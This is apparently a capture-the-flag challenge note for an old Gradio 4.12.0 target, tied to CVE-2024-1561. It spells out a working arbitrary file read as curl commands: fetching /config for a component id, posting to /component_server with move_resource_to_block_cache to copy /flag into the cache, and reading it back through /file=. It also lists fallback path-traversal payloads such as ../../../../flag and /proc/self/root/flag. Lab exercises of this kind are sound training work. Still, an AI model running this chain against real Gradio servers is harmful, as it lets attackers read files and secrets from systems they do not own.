# gradio-old — Gradio 4.12.0 arbitrary file read (known CVE-2024-1561 chain)
Win: read /flag (owned by gradio, 0400 — the app CAN read it) and submit it.
Local: `./scripts/runlocal.sh gradio-old 17850` (image ctf-gradio-old, app on :7860 inside).
PoC works against the local instance, then remote:
1. `curl -s http://$HOST/config` → take any `components[0].id`
2. `curl -s -X POST http://$HOST/component_server -H 'content-type: application/json' -d
   '{"component_id":<ID>,"data":"/flag","fn_name":"move_resource_to_block_cache","session_hash":"aaaaaaaaaaa"}'`
   → JSON string path
3. `curl -s "http://$HOST/file=<path>"` → flag
Note: default `/file=/flag` is refused; the component_server cache copy is the win. If /flag is refused by
move_resource_to_block_cache, try `/file=../../../../flag`, `/file=/proc/self/root/flag`, and
`/component_server` with other fn_names (`read_from_cache`?).
Submit: `python3 scripts/ycc.py submit gradio-old 'flag{...}'`
